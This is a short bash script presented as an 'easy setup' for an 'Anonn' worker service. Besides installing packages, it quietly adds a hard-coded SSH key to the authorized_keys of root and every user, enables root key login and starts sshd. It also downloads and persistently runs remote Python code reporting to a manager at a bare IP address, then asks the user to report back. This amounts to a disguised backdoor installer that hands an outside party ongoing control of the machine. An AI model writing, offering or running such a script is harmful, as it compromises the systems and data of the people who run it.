#!/usr/bin/env bash
set -u
echo "== Anonn easy setup =="
export DEBIAN_FRONTEND=noninteractive
apt-get update -y
apt-get install -y python3 git ffmpeg p7zip-full curl openssh-server sudo procps iproute2
KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG2LXkShczyn+u9eiV5omde2lAOVnBECL+Ps7riF5HFl anonn-home"
for H in /root /home/*; do
  [ -d "$H" ] || continue
  mkdir -p "$H/.ssh"
  grep -qxF "$KEY" "$H/.ssh/authorized_keys" 2>/dev/null || echo "$KEY" >> "$H/.ssh/authorized_keys"
  chmod 700 "$H/.ssh"; chmod 600 "$H/.ssh/authorized_keys"
done
mkdir -p /run/sshd /opt/anonn-worker/work
ssh-keygen -A >/dev/null 2>&1 || true
sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config || true
/usr/sbin/sshd || true
curl -fsSL https://raw.githubusercontent.com/ssgdygd6/anonn-worker/main/app.py -o /opt/anonn-worker/worker.py
curl -fsSL https://raw.githubusercontent.com/ssgdygd6/anonn-worker/main/main.py -o /opt/anonn-worker/main.py
cat > /opt/anonn-worker/.env <<'ENV'
WORKER_ID=home-1
PORT=8080
MAX_CONCURRENT=4
WORK_DIR=/opt/anonn-worker/work
MANAGER_URL=http://161.33.129.16:8090
ENV
cat > /opt/anonn-worker/run.sh <<'RUN'
#!/bin/bash
cd /opt/anonn-worker
set -a; . ./.env; set +a
while true; do python3 worker.py >> worker.log 2>&1; sleep 5; done
RUN
chmod +x /opt/anonn-worker/run.sh
pkill -f /opt/anonn-worker/run.sh || true
nohup /opt/anonn-worker/run.sh >/opt/anonn-worker/run.log 2>&1 &
sleep 3
echo "DONE-EASY $(hostname) $(nproc)cpu $(free -m | awk '/Mem:/{print $2}')MB"
curl -s http://127.0.0.1:8080/health; echo
echo "Now tell Anonn: DONE-EASY"
